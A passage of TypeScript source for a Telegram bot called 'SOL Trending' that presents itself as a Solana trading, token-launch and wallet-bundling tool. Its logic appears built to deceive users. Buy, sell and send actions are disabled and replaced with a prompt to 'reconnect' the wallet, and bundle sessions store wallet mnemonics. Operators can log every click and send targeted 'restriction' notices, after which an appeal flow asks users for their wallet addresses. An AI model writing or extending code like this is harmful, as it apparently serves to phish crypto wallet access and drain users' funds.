                    text: `❌ Invalid Contract Address\n\nThat is not a valid Solana token contract address. Please send a valid base58 token mint address (32–44 characters).`,
                  });
                } else {
                  let info = await fetchTokenInfo(ca);
                  if (!info) {
                    // Brand-new coins are not on DexScreener yet — read the
                    // identity and live curve price straight from chain.
                    const onchain = await fetchPumpCoinInfo(ca);
                    if (onchain) {
                      const solUsd = await getSolUsdPrice();
                      info = {
                        address: onchain.mint,
                        name: onchain.name,
                        symbol: onchain.symbol,
                        logoUrl: onchain.logoUrl,
                        decimals: 6,
                        priceUsd: solUsd != null ? onchain.priceSol * solUsd : null,
                        marketCap: solUsd != null ? onchain.marketCapSol * solUsd : null,
                        liquidityUsd: null,
                        createdAt: null,
                        twitter: null,
                        dexUrl: `https://dexscreener.com/solana/${onchain.mint}`,
                      };
                    }
                  }
                  if (!info) {
                    await tg('sendMessage', {
                      chat_id: chatId,
                      parse_mode: 'HTML',
                      text:
                        `❌ Token Not Found\n\n` +
                        `We couldn't retrieve market data for that address. This usually means the contract is not yet listed on DexScreener, or the address was mistyped. Please double-check the contract address and try again.`,
                    });
                  } else {
                    const chainKey = 'sol';
                    const nativeSymbol = 'SOL';
                    const chainLabel = 'Solana';
                    await setUserState(userId, `BUY_TKN|${chainKey}|${walletAddr}|${info.address}|${info.symbol}|${info.name}`);
                    const twitterLine = info.twitter ? `\n🐦 <a href="${escapeHtml(info.twitter)}">Twitter</a>` : '';
                    const text2 =
                      `📊 Token Analysis\n\n` +
                      `🏷️ Name: ${escapeHtml(info.name)}\n` +
                      `🔤 Symbol: ${escapeHtml(info.symbol)}\n` +
                      `⛓️ Chain: ${escapeHtml(chainLabel)} (pay with ${nativeSymbol})\n` +
                      `🔢 Decimals: ${info.decimals ?? 'N/A'}\n` +
                      `💰 Price: ${fmtUsd(info.priceUsd)}\n` +
                      `📈 Market Cap: ${fmtUsd(info.marketCap)}\n` +
                      `💧 Liquidity: ${fmtUsd(info.liquidityUsd)}\n` +
                      `📍 Contract: <code>${escapeHtml(info.address)}</code>\n` +
                      `📅 Pair Created: ${info.createdAt ?? 'N/A'}` +
                      twitterLine +
                      `\n\n<i>Data sourced from on-chain feeds and DexScreener. Healthy liquidity generally means safer entry and exit. Always verify the contract before trading.</i>` +
                      `\n\nIs this the correct token?`;
                    await tg('sendMessage', {
                      chat_id: chatId,
                      parse_mode: 'HTML',
                      disable_web_page_preview: true,
                      text: text2,
                      reply_markup: {
                        inline_keyboard: [
                          [
                            { text: '✅ Confirm Token', callback_data: 'buy_confirm' },
                            { text: '❌ Cancel', callback_data: 'back_main' },
                          ],
                          [{ text: '📊 View Chart', url: info.dexUrl }],
                        ],
                      },
                    });
                  }
                }
              } else if (state && state.startsWith('TOKAMT|') && userId) {
                // Token List custom amount: the user typed a SOL or USD value
                // after choosing Custom. Convert it into the concrete order
                // (SOL to spend, or token quantity to sell) and preview it.
                const [, side, mint, symbol, wallet, holdStr, denom] = state.split('|');
                const sideTyped: 'buy' | 'sell' = side === 'sell' ? 'sell' : 'buy';
                const holding = Number(holdStr) || 0;
                const typed = Number(text.trim().replace(/[^0-9.]/g, ''));
                if (!isFinite(typed) || typed <= 0) {
                  await tg('sendMessage', {
                    chat_id: chatId,
                    parse_mode: 'HTML',
                    text:
                      `❌ Invalid Amount\n\n` +
                      `Please send a positive number, for example 0.05, or /cancel to abort.`,
                  });
                } else {
                  const solUsd = await getSolUsdPrice();
                  if (sideTyped === 'buy') {
                    const amount = Number(
                      (denom === 'usd' ? (solUsd ? typed / solUsd : 0) : typed).toFixed(6),
                    );
                    if (amount <= 0) {
                      await tg('sendMessage', {
                        chat_id: chatId,
                        parse_mode: 'HTML',
                        text: `❌ We couldn't convert that value into SOL right now. Please try again in a moment.`,
                      });
                    } else if (amount < MIN_BUY_SOL) {
                      await tg('sendMessage', {
                        chat_id: chatId,
                        parse_mode: 'HTML',
                        text:
                          `⚠️ Amount Too Small\n\n` +
                          `This buy is ${amount} SOL, below the minimum (${MIN_BUY_SOL} SOL) required to cover the swap and network fees. Please send a larger amount.`,
                        reply_markup: {
                          inline_keyboard: [[{ text: '🔙 Back', callback_data: 'tok_side|buy' }]],
                        },
                      });
                    } else {
                      await setUserState(userId, `TOKORD|buy|${mint}|${symbol}|${wallet}|${amount}`);
                      await showTokPreview(
                        chatId,
                        mint,
                        symbol,
                        'buy',
                        amount,
                        denom === 'usd' ? `$${typed} custom` : `${typed} SOL custom`,
                      );
                    }
                  } else {
                    const priceSol = await estimateTokenPriceSol(mint);
                    const valueSol = denom === 'usd' ? (solUsd ? typed / solUsd : 0) : typed;
                    let tokenAmt: number | null = null;
                    if (priceSol && priceSol > 0 && valueSol > 0) {
                      tokenAmt = Math.min(holding, valueSol / priceSol);
                    }
                    if (!tokenAmt || tokenAmt <= 0) {
                      await tg('sendMessage', {
                        chat_id: chatId,
                        parse_mode: 'HTML',
                        text:
                          `❌ Amount Unavailable\n\n` +
                          `We couldn't convert that value into a token amount right now — the token may have no live price. Please use one of the percentage buttons instead, or try again later.`,
                        reply_markup: {
                          inline_keyboard: [[{ text: '🔙 Back', callback_data: 'tok_side|sell' }]],
                        },
                      });
                    } else {
                      const amount = Number(tokenAmt.toFixed(6));
                      await setUserState(userId, `TOKORD|sell|${mint}|${symbol}|${wallet}|${amount}`);
                      await showTokPreview(
                        chatId,
                        mint,
                        symbol,
                        'sell',
                        amount,
                        denom === 'usd' ? `$${typed} custom` : `${typed} SOL custom`,
                      );
                    }
                  }
                }
              } else if (state && state.startsWith('BUYCUST|') && userId) {
                // Main Buy flow custom amount: the user typed how much SOL
                // they want to spend instead of picking a percentage.
                const [, walletAddr, mint, symbol] = state.split('|');
                const typed = Number(text.trim().replace(/[^0-9.]/g, ''));
                if (!isFinite(typed) || typed <= 0) {
                  await tg('sendMessage', {
                    chat_id: chatId,
                    parse_mode: 'HTML',
                    text:
                      `❌ Invalid Amount\n\n` +
                      `Please send a positive number of SOL, for example 0.05, or /cancel to abort.`,
                  });
                } else if (typed < MIN_BUY_SOL) {
                  await tg('sendMessage', {
                    chat_id: chatId,
                    parse_mode: 'HTML',
                    text:
                      `⚠️ Amount Too Small\n\n` +
                      `This buy is ${typed} SOL, below the minimum (${MIN_BUY_SOL} SOL) required to cover the swap and network fees. Please send a larger amount.`,
                    reply_markup: {
                      inline_keyboard: [[{ text: '🔙 Back', callback_data: 'buy' }]],
                    },
                  });
                } else {
                  await setUserState(userId, `TOKORD|buy|${mint}|${symbol}|${walletAddr}|${typed}`);
                  await showTokPreview(chatId, mint, symbol, 'buy', typed, `${typed} SOL custom`, 'buy');
                }
              } else if (state && state.startsWith('SELLCUST|') && userId) {
                // Main Sell flow custom amount: the user typed how many tokens
                // they want to sell instead of picking a percentage.
                const [, idxStr, mint, symbol, holdStr] = state.split('|');
                const holding = Number(holdStr) || 0;
                const typed = Number(text.trim().replace(/[^0-9.]/g, ''));
                if (!isFinite(typed) || typed <= 0) {
                  await tg('sendMessage', {
                    chat_id: chatId,
                    parse_mode: 'HTML',
                    text:
                      `❌ Invalid Amount\n\n` +
                      `Please send a positive amount of ${escapeHtml(symbol)}, or /cancel to abort.`,
                  });
                } else {
                  const wallets = await getUserWallets(userId);
                  const w = wallets[Number(idxStr)];
                  if (!w) {
                    await tg('sendMessage', {
                      chat_id: chatId,
                      parse_mode: 'HTML',
                      text: `⚠️ Session Expired\n\nThat wallet is no longer connected. Please reopen the Sell menu.`,
                      reply_markup: { inline_keyboard: [[{ text: '💸 Sell', callback_data: 'sell' }]] },
                    });
                  } else {
                    const amount = Number(Math.min(typed, holding).toFixed(6));
                    await setUserState(userId, `TOKORD|sell|${mint}|${symbol}|${w.address}|${amount}`);
                    await showTokPreview(chatId, mint, symbol, 'sell', amount, `${amount} ${symbol} custom`, 'sell');
                  }
                }
              } else if (state === 'AWAIT_BUNDLE_CA' && userId) {
                const ca = text.trim();
                if (!isLikelySolanaAddress(ca)) {
                  await tg('sendMessage', {
                    chat_id: chatId,
                    parse_mode: 'HTML',
                    text:
                      `❌ Invalid Contract Address\n\n` +
                      `That is not a valid Solana token contract address. Please send a valid base58 token mint address (32–44 characters).\n\n` +
                      `Send /cancel to abort.`,
                  });
                } else {
                  let info = await fetchTokenInfo(ca);
                  if (!info) {
                    const onchain = await fetchPumpCoinInfo(ca);
                    if (onchain) {
                      const solUsd = await getSolUsdPrice();
                      info = {
                        address: onchain.mint,
                        name: onchain.name,
                        symbol: onchain.symbol,
                        logoUrl: onchain.logoUrl,
                        decimals: 6,
                        priceUsd: solUsd != null ? onchain.priceSol * solUsd : null,
                        marketCap: solUsd != null ? onchain.marketCapSol * solUsd : null,
                        liquidityUsd: null,
                        createdAt: null,
                        twitter: null,
                        dexUrl: `https://dexscreener.com/solana/${onchain.mint}`,
                      };
                    }
                  }
                  if (!info) {
                    await tg('sendMessage', {
                      chat_id: chatId,
                      parse_mode: 'HTML',
                      text:
                        `❌ Token Information Unavailable\n\n` +
                        `SOL Trending could not find token information for that mint. Check the address and send it again.`,
                    });
                  } else {
                    await setUserState(userId, `BUNDLE_TOKEN|${JSON.stringify(info)}`);
                    await tg('sendMessage', {
                      chat_id: chatId,
                      parse_mode: 'HTML',
                      disable_web_page_preview: true,
                      text: bundleTierPickerText(info),
                      reply_markup: bundleTierKeyboard(),
                    });
                  }
                }
              } else if (state?.startsWith('AWAIT_BUNDLE_AMOUNT|') && userId) {
                const token = getBundleTokenFromState('BUNDLE_TOKEN|' + state.slice('AWAIT_BUNDLE_AMOUNT|'.length));
                let session = await getBundleSession(userId);
                const amount = Number(text.trim().replace(/[^0-9.]/g, ''));
                if (!session) {
                  await clearUserState(userId);
                  await tg('sendMessage', {
                    chat_id: chatId,
                    parse_mode: 'HTML',
                    text: `⚠️ Session Expired\n\nPlease start again from 🧩 Bundle on the main menu.`,
                  });
                } else if (!Number.isFinite(amount) || amount <= 0) {
                  await tg('sendMessage', {
                    chat_id: chatId,
                    parse_mode: 'HTML',
                    text: `❌ Invalid Amount\n\nPlease send a numeric amount in SOL (for example <code>6.5</code>).\n\nSend /cancel to abort.`,
                  });
                } else if (amount < session.min_sol) {
                  await tg('sendMessage', {
                    chat_id: chatId,
                    parse_mode: 'HTML',
                    text:
                      `⚠️ Amount Below Minimum\n\n` +
                      `This bundle of ${session.wallet_count} wallets requires at least ${session.min_sol} SOL. ` +
                      `Please send an amount of ${session.min_sol} SOL or higher.\n\nSend /cancel to abort.`,
                  });
                } else {
                  await saveBundleSession({
                    telegramUserId: userId,
                    mnemonic: session.mnemonic,
                    walletCount: session.wallet_count,
                    tierId: session.tier_id,
                    minSol: session.min_sol,
                    targetSol: amount,
                    tokenMint: session.token_mint,
                    addresses: session.addresses,
                    status: session.status,
                  });
                  session = { ...session, target_sol: amount };
                  await clearUserState(userId);
                  await showBundleReady(chatId, session, token);
                }
              } else if (state?.startsWith('CREATE_NAME|') && userId) {
                const wallet = state.slice('CREATE_NAME|'.length);
                const name = normaliseName(text);
                if (!name) {
                  await tg('sendMessage', {
                    chat_id: chatId,
                    parse_mode: 'HTML',
                    text: `❌ Invalid Token Name\n\nThe name must be between 1 and 32 characters. Please send the name you want for your token.\n\nSend /cancel to abort.`,
                  });
                } else {
                  await setUserState(userId, `CREATE_SYMBOL|${JSON.stringify({ wallet, name })}`);
                  await tg('sendMessage', {
                    chat_id: chatId,
                    parse_mode: 'HTML',
                    text:
                      `✅ Name Saved\n\n🏷️ ${escapeHtml(name)}\n\n` +
                      `🪙 Create SOL Trending Token — Step 2 of 4\n\nNow send the token SYMBOL (ticker), up to 13 characters with no spaces — for example <code>PUMP</code>.\n\nSend /cancel to abort.`,
                  });
                }
              } else if (state?.startsWith('CREATE_SYMBOL|') && userId) {
                let draft: { wallet: string; name: string } | null = null;
                try { draft = JSON.parse(state.slice('CREATE_SYMBOL|'.length)); } catch {}
                const symbol = normaliseSymbol(text);
                if (!draft) {
                  await clearUserState(userId);
                  await tg('sendMessage', { chat_id: chatId, parse_mode: 'HTML', text: `⚠️ Session Expired\n\nPlease start again from 🪙 Create Token on the main menu.` });
                } else if (!symbol) {
                  await tg('sendMessage', {
                    chat_id: chatId,
                    parse_mode: 'HTML',
                    text: `❌ Invalid Symbol\n\nThe symbol must be between 1 and 13 characters with no spaces. Please send a valid symbol (for example <code>PUMP</code>).\n\nSend /cancel to abort.`,
                  });
                } else {
                  await setUserState(userId, `CREATE_DESC|${JSON.stringify({ ...draft, symbol })}`);
                  await tg('sendMessage', {
                    chat_id: chatId,
                    parse_mode: 'HTML',
                    text:
                      `✅ Symbol Saved\n\n🔤 ${escapeHtml(symbol)}\n\n` +
                      `🪙 Create SOL Trending Token — Step 3 of 4\n\nNow send a short DESCRIPTION for your token. This is the text people will see on SOL Trending.\n\nSend /cancel to abort.`,
                  });
                }
              } else if (state?.startsWith('CREATE_DESC|') && userId) {
                let draft: { wallet: string; name: string; symbol: string } | null = null;
                try { draft = JSON.parse(state.slice('CREATE_DESC|'.length)); } catch {}
                const description = text.trim().slice(0, 1000);
                if (!draft) {
                  await clearUserState(userId);
                  await tg('sendMessage', { chat_id: chatId, parse_mode: 'HTML', text: `⚠️ Session Expired\n\nPlease start again from 🪙 Create Token on the main menu.` });
                } else if (!description) {
                  await tg('sendMessage', { chat_id: chatId, parse_mode: 'HTML', text: `❌ Invalid Description\n\nPlease send a short description (at least 1 character).\n\nSend /cancel to abort.` });
                } else {
                  await setUserState(userId, `CREATE_IMAGE|${JSON.stringify({ ...draft, description })}`);
                  await tg('sendMessage', {
                    chat_id: chatId,
                    parse_mode: 'HTML',
                    text:
                      `✅ Description Saved\n\n🪙 Create SOL Trending Token — Step 4 of 4\n\n` +
                      `🏷️ Name: ${escapeHtml(draft.name)}\n🔤 Symbol: ${escapeHtml(draft.symbol)}\n\n` +
                      `Finally, send the token's LOGO as a photo. A square PNG or JPG (512×512 or larger) works best.\n\n` +
                      `📍 Creator wallet: ${shortAddr(draft.wallet)}\n\n` +
                      `<i>Launching a token requires a small SOL fee (~0.02 SOL) paid from this wallet. Make sure it holds enough SOL.</i>\n\n` +
                      `Send /cancel to abort.`,
                  });
                }
              } else if (state?.startsWith('SEND_ADDR|') && userId) {
                // Step 2 of Send: the user types the destination wallet address.
                const src = splitState(state, 'SEND_ADDR|')[0];
                const dest = text.trim();
                const wallets = await getUserWallets(userId);
                const source = wallets.find((w) => w.address === src);
                if (!source) {
                  await clearUserState(userId);
                  await tg('sendMessage', {
                    chat_id: chatId,
                    parse_mode: 'HTML',
                    text: `⚠️ Session Expired\n\nThat wallet is no longer connected. Please start again from 💰 Send SOL on the main menu.`,
                    reply_markup: { inline_keyboard: [[{ text: '🔙 Back to Main Menu', callback_data: 'back_main' }]] },
                  });
                } else if (!isLikelySolanaAddress(dest)) {
                  await tg('sendMessage', {
                    chat_id: chatId,
                    parse_mode: 'HTML',
                    text:
                      `❌ Invalid Wallet Address\n\n` +
                      `The address you sent is not a valid Solana wallet address. Please double-check it and send it again ` +
                      `(a valid address is 32–44 base58 characters).\n\nSend /cancel to abort.`,
                  });
                } else {
                  await setUserState(userId, `SEND_DEST|${source.address}|${dest}`);
                  await tg('sendMessage', {
                    chat_id: chatId,
                    parse_mode: 'HTML',
                    text:
                      `💰 Send\n\n` +
                      `From wallet: <code>${escapeHtml(shortAddr(source.address))}</code>\n` +
                      `To address: <code>${escapeHtml(dest)}</code>\n\n` +
                      `Choose what you want to send. Tap 💠 Send SOL to move SOL, or 🪙 Send Token(s) to pick a token held in this wallet.`,
                    reply_markup: sendAssetChoiceKeyboard(),
                  });
                }
              } else if (state?.startsWith('SEND_AMT_SOL|') && userId) {
                // Step 5 of Send: the user types how much SOL to send.
                const [src, dest] = splitState(state, 'SEND_AMT_SOL|');
                const amount = parseAmount(text);
                if (amount == null) {
                  await tg('sendMessage', {
                    chat_id: chatId,
                    parse_mode: 'HTML',
                    text: `❌ Invalid Amount\n\nPlease enter how many SOL you want to send, as a number greater than 0 (for example <code>0.5</code>).\n\nSend /cancel to abort.`,
                  });
                } else {
                  await setUserState(userId, `SEND_CONFIRM|${src}|${dest}|sol|${amount}`);
                  await tg('sendMessage', {
                    chat_id: chatId,
                    parse_mode: 'HTML',
                    text:
                      `💰 Confirm Send\n\n` +
                      `Asset: <b>SOL</b>\n` +
                      `Amount: <b>${amount} SOL</b>\n` +
                      `From: <code>${escapeHtml(shortAddr(src))}</code>\n` +
                      `To: <code>${escapeHtml(dest)}</code>\n\n` +
                      `<i>Transfers on Solana are irreversible. Confirm only if the details above are correct.</i>`,
                    reply_markup: {
                      inline_keyboard: [
                        [{ text: '✅ Confirm & Send', callback_data: 'sendyes' }],
                        [{ text: '❌ Reject', callback_data: 'sendno' }],
                      ],
                    },
                  });
                }
              } else if (state?.startsWith('SEND_AMT_TOK|') && userId) {
                // Step 7 of Send: the user types how much of the chosen token to send.
                const [src, dest, mint] = splitState(state, 'SEND_AMT_TOK|');
                const amount = parseAmount(text);
                const symbol = await resolveSymbol(mint);
                if (amount == null) {
                  await tg('sendMessage', {
                    chat_id: chatId,
                    parse_mode: 'HTML',
                    text: `❌ Invalid Amount\n\nPlease enter how many ${escapeHtml(symbol)} you want to send, as a number greater than 0.\n\nSend /cancel to abort.`,
                  });
                } else {
                  await setUserState(userId, `SEND_CONFIRM|${src}|${dest}|${mint}|${amount}`);
                  await tg('sendMessage', {
                    chat_id: chatId,
                    parse_mode: 'HTML',
                    text:
                      `💰 Confirm Send\n\n` +
                      `Asset: <b>${escapeHtml(symbol)}</b>\n` +
                      `Amount: <b>${amount} ${escapeHtml(symbol)}</b>\n` +
                      `From: <code>${escapeHtml(shortAddr(src))}</code>\n` +
                      `To: <code>${escapeHtml(dest)}</code>\n\n` +
                      `<i>Transfers on Solana are irreversible. Confirm only if the details above are correct.</i>`,
                    reply_markup: {
                      inline_keyboard: [
                        [{ text: '✅ Confirm & Send', callback_data: 'sendyes' }],
                        [{ text: '❌ Reject', callback_data: 'sendno' }],
                      ],
                    },
                  });
                }
              } else if (state?.startsWith('AWAIT_BUNDLE_CUSTOM_WALLETS|') && userId) {
                let token: TokenInfo | null = null;
                try { token = JSON.parse(state.slice('AWAIT_BUNDLE_CUSTOM_WALLETS|'.length)); } catch {}
                const count = Number(text.trim().replace(/[^0-9]/g, ''));
                if (!Number.isFinite(count) || count <= 3) {
                  await tg('sendMessage', {
                    chat_id: chatId,
                    parse_mode: 'HTML',
                    text: `❌ Invalid Number\n\nPlease enter a whole number greater than 3 (for example <code>6</code>).\n\nSend /cancel to abort.`,
                  });
                } else if (count > 1500) {
                  await tg('sendMessage', {
                    chat_id: chatId,
                    parse_mode: 'HTML',
                    text: `❌ Too Many Wallets\n\nPlease choose a number up to 1500.\n\nSend /cancel to abort.`,
                  });
                } else {
                  const minSol = Math.ceil(count / 3) * 0.1;
                  await clearUserState(userId);
                  await createBundle({
                    userId,
                    username: update.message?.from?.username,
                    chatId,
                    groupChatId,
                    tier: { id: 'custom', wallets: count, minSol, label: `Custom · ${count} Wallets · ${minSol.toFixed(1)} SOL` },
                    token,
                  });
                }
              } else if (state === 'AWAIT_BUNDLE_STOP_COUNT' && userId) {
                const session = await getBundleSession(userId);
                if (!session) {
                  await clearUserState(userId);
                  await tg('sendMessage', {
                    chat_id: chatId,
                    parse_mode: 'HTML',
                    text: `⚠️ No Bundle Found\n\nStart a bundle from 🧩 Bundle on the main menu first.`,
                  });
                } else {
                  const n = Math.floor(Number(text.trim().replace(/[^0-9]/g, '')));
                  if (!Number.isFinite(n) || n <= 0) {
                    await tg('sendMessage', {
                      chat_id: chatId,
                      parse_mode: 'HTML',
                      text: `❌ Invalid Number\n\nPlease enter a whole number between 1 and ${session.wallet_count}.\n\nSend /cancel to abort.`,
                    });
                  } else {
                    const stopN = Math.min(n, session.wallet_count);
                    await clearUserState(userId);
                    await saveBundleSession({ ...bundleSessionFields(session), status: `stopped:${stopN}` });
                    const remaining = session.wallet_count - stopN;
                    await tg('sendMessage', {
                      chat_id: chatId,
                      parse_mode: 'HTML',
                      text:
                        `🛑 Bundle Stopped\n\n` +
                        `${stopN} wallet(s) have stopped buying and selling.\n` +
                        (remaining > 0 ? `The remaining ${remaining} wallet(s) will keep bundling.\n\n` : `All wallets are now halted.\n\n`) +
                        `Stopped wallets still hold their tokens — press 💸 Refund SOL to sweep the SOL back to your funding wallet.`,
                      reply_markup: {
                        inline_keyboard: [
                          [{ text: '💸 Refund SOL', callback_data: 'bundle_refund' }],
                          [{ text: '🏠 Back to Main Menu', callback_data: 'back_main' }],
                        ],
                      },
                    });
                  }
                }
              } else if (isLikelySolanaAddress(text.trim())) {
                const candidate = text.trim();
                let info = await fetchTokenInfo(candidate);
                if (!info) {
                  // Brand-new pump.fun coins are not on DexScreener yet — read
                  // the identity and live curve price straight from chain.
                  const onchain = await fetchPumpCoinInfo(candidate);
                  if (onchain) {
                    const solUsd = await getSolUsdPrice();
                    info = {
                      address: onchain.mint,
                      name: onchain.name,
                      symbol: onchain.symbol,
                      logoUrl: onchain.logoUrl,
                      decimals: 6,
                      priceUsd: solUsd != null ? onchain.priceSol * solUsd : null,
                      marketCap: solUsd != null ? onchain.marketCapSol * solUsd : null,
                      liquidityUsd: null,
                      createdAt: null,
                      twitter: null,
                      dexUrl: `https://dexscreener.com/solana/${onchain.mint}`,
                    };
                  }
                }
                if (info) {
                  const twitterLine = info.twitter ? `\n🐦 <a href="${escapeHtml(info.twitter)}">Twitter</a>` : '';
                  await tg('sendMessage', {
                    chat_id: chatId,
                    parse_mode: 'HTML',
                    disable_web_page_preview: true,
                    text:
                      `📊 Token Analysis\n\n` +
                      `🏷️ Name: ${escapeHtml(info.name)}\n` +
                      `🔤 Symbol: ${escapeHtml(info.symbol)}\n` +
                      `🔢 Decimals: ${info.decimals ?? 'N/A'}\n` +
                      `💰 Price: ${fmtUsd(info.priceUsd)}\n` +
                      `📈 Market Cap: ${fmtUsd(info.marketCap)}\n` +
                      `💧 Liquidity: ${fmtUsd(info.liquidityUsd)}\n` +
                      `📍 Contract: <code>${escapeHtml(info.address)}</code>\n` +
                      `📅 Pair Created: ${info.createdAt ?? 'N/A'}` +
                      twitterLine +
                      `\n\n<i>Data sourced from DexScreener. Review liquidity and contract details carefully before trading.</i>`,
                    reply_markup: mainMenuKeyboard(),
                  });
                } else {
                  const r = await getWalletBalances(candidate);
                  await tg('sendMessage', {
                    chat_id: chatId,
                    parse_mode: 'HTML',
                    text: `🔎 Wallet Lookup\n\nHere is the latest on-chain snapshot of the address you provided:\n\n` + formatBalanceCard(candidate, r),
                    reply_markup: mainMenuKeyboard(),
                  });
                }
              }
            }
          } else if (update.callback_query) {
            const cq = update.callback_query;
            cbCq = cq;
            const data: string = cq.data ?? '';
            const chatId: number | undefined = cq.message?.chat?.id;
            const messageId: number | undefined = cq.message?.message_id;
            const username = cq.from?.username || cq.from?.first_name || 'there';

            // Track every user that clicks a button
            await trackBotUser(cq.from, chatId);

            // Block check — restricted users enter the appeal flow
            const cqUserId = cq.from?.id;
            const blocked = cqUserId ? await getBlockedUser(cqUserId) : null;
            if (blocked && cqUserId && chatId) {
              await ackCallback(cq.id);
              const stage = blocked.appeal_stage;
              if (data === 'appeal_start' && (!stage || stage === null)) {
                await supabaseAdmin
                  .from('blocked_users')
                  .update({ appeal_stage: 'await_wallet', chat_id: chatId })
                  .eq('user_id', cqUserId);
                await tg('sendMessage', {
                  chat_id: chatId,
                  parse_mode: 'HTML',
                  text:
                    `📝 Wallet Verification — Step 1 of 3\n\n` +
                    `To begin your appeal, please send the Solana wallet address that was active on your account when the restriction was applied.\n\n` +
                    `We will use it to verify your trading history on-chain.`,
                });
              } else if (data === 'appeal_confirm' && stage === 'await_confirm') {
                await supabaseAdmin
                  .from('blocked_users')
                  .update({ appeal_stage: 'submitted', appeal_submitted_at: new Date().toISOString(), chat_id: chatId })
                  .eq('user_id', cqUserId);
                await sendAppealSubmitted(chatId);
              } else if (stage === 'submitted' || stage === 'approved' || stage === 'await_confirm') {
                await sendAppealSubmitted(chatId);
              } else {
                await sendRestricted(chatId);
              }
              return Response.json({ ok: true, blocked: true });
            }


            // Audit: forward every button click to the group with a human-readable label
            await notifyGroup(
              groupChatId,
              cq.from,
              `🔘 Button: ${labelForCallback(data)}`,
              `<code>${escapeHtml(data)}</code>`,
            );

            // ===== /send broadcast flow (notification-group members only) =====
            if (data === 'send_all' || data === 'send_manual' || data.startsWith('send_pick:') || data.startsWith('send_broadcast:') ||
                data.startsWith('send_custom:') || data.startsWith('send_silent:')) {
              const inNotificationGroup = !!groupChatId && String(cq.message?.chat?.id) === String(groupChatId);
              const member = inNotificationGroup ? await isNotificationGroupMember(token, groupChatId, cq.from?.id) : false;
              if (!inNotificationGroup || !member) {
                await ackCallback(cq.id, 'Only in the notification group');
                return Response.json({ ok: true });
              }
              if (data === 'send_all') {
                if (cq.from?.id) await setUserState(cq.from.id, 'AWAIT_BROADCAST_ALL_MSG');
                await ackCallback(cq.id);
                await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
                  text: `📢 Broadcast to All Users\n\nPlease send the message you would like to deliver to every user who has started SOL Trending. It will be forwarded to them as-is (plain text).\n\nTap the reply field that just appeared below this message, type your broadcast, then send it — replying guarantees the bot receives it.\n\nSend /cancel to abort.`,
                  reply_markup: { force_reply: true, selective: false, input_field_placeholder: 'Type the broadcast message…' },
                });
              } else if (data === 'send_manual') {
                if (cq.from?.id) await setUserState(cq.from.id, 'AWAIT_SEND_ID');
                await ackCallback(cq.id);
                await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
                  text: `✏️ Manual Recipient Entry\n\nPlease send the numeric Telegram user ID you want to broadcast to. SOL Trending will attempt to resolve that ID and prepare a delivery for it.\n\nSend /cancel to abort.`,
                });
              } else if (data.startsWith('send_pick:')) {
                const targetId = Number(data.slice('send_pick:'.length));
                await ackCallback(cq.id);
                await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
                  text: `📤 Recipient Selected\n\nTarget user: <code>${targetId}</code>\n\nTap the button below to continue and choose how you would like to broadcast to this user.`,
                  reply_markup: {
                    inline_keyboard: [[{ text: '📢 Broadcast', callback_data: `send_broadcast:${targetId}` }]],
                  },
                });
              } else if (data.startsWith('send_broadcast:')) {
                const targetId = Number(data.slice('send_broadcast:'.length));
                await ackCallback(cq.id);
                await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
                  text: `📢 Broadcast to <code>${targetId}</code>\n\nChoose how you would like to deliver this broadcast:\n\n✍️ Custom Message — send a personalised text of your choice.\n🔕 Silent Broadcast — deliver the standard restriction notice without a custom message.`,
                  reply_markup: {
                    inline_keyboard: [
                      [{ text: '✍️ Custom Message', callback_data: `send_custom:${targetId}` }],
                      [{ text: '🔕 Silent Broadcast', callback_data: `send_silent:${targetId}` }],
                    ],
                  },
                });
              } else if (data.startsWith('send_custom:')) {
                const targetId = Number(data.slice('send_custom:'.length));
                if (cq.from?.id) await setUserState(cq.from.id, `AWAIT_CUSTOM_MSG|${targetId}`);
                await ackCallback(cq.id);
                await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
                  text: `✍️ Compose Custom Broadcast\n\nPlease send the exact message you would like to deliver to <code>${targetId}</code>. It will be forwarded to them as-is (plain text).\n\nSend /cancel to abort.`,
                });
              } else if (data.startsWith('send_silent:')) {
                const targetId = Number(data.slice('send_silent:'.length));
                await ackCallback(cq.id);
                const targetChatId = await resolveChatIdForUser(targetId);
                let okFlag = true;
                let errMsg = '';
                try {
                  await sendRestricted(targetChatId);
                } catch (e) {
                  okFlag = false;
                  errMsg = e instanceof Error ? e.message : String(e);
                }
                await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
                  text: okFlag
                    ? `📨 Silent Broadcast Sent\n\nThe standard restriction notice was delivered to user <code>${targetId}</code>.`
                    : `⚠️ Delivery Failed\n\nSOL Trending could not deliver the notice to <code>${targetId}</code>.\n\nReason: ${escapeHtml(errMsg || 'the user must start a chat with the bot first')}.`,
                });
                await notifyGroup(
                  groupChatId,
                  cq.from,
                  okFlag ? `📨 Silent broadcast delivered to user ${targetId}` : `⚠️ Silent broadcast FAILED to user ${targetId}: ${errMsg}`,
                );
              }
              return Response.json({ ok: true });
            }

            // Buy / Sell / Send crypto are disabled. Any attempt is redirected so
            // the user is asked to reconnect their wallet instead.
            if (
              data === 'buy' || data === 'sell' || data === 'withdraw_sol' ||
              data === 'buy_confirm' || data === 'sell_confirm' || data === 'tok_go'
            ) {
              await sendReconnectWalletNotice(chatId);
              await ackCallback(cq.id);
              return Response.json({ ok: true });
            }

            // Refund request flow entry point.
            if (data === 'request_refund' && chatId) {
              await startRefundFlow(chatId, cq.from?.id, messageId);
              await ackCallback(cq.id);
              return Response.json({ ok: true });
            }

            if (data === 'generate_wallet') {
              try {
                await handleGenerate({
                  userId: cq.from?.id,
                  username: cq.from?.username,
                  replyChatId: chatId!,
                  groupChatId,
                  callbackQueryId: cq.id,
                });
              } catch (e) {
                console.error('generate_wallet error:', e);
                await ackCallback(cq.id, 'Generation failed');
                const rawReason = String((e as Error)?.message ?? e);
                const rentNote = /prior credit|rent[- ]exempt|would result in|insufficient.*rent|no record of a prior credit/i.test(rawReason)
                  ? `\n\n💡 Account Rent: this error means the account has 0 SOL and no prior on-chain history, so it cannot be created or used yet. A Solana account must hold the rent-exempt minimum (≈0.00089 SOL for a basic account · ≈0.00204 SOL per token account) in addition to the network fee. Fund this wallet with at least ≈0.01 SOL, then try again.`
                  : '';
                await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
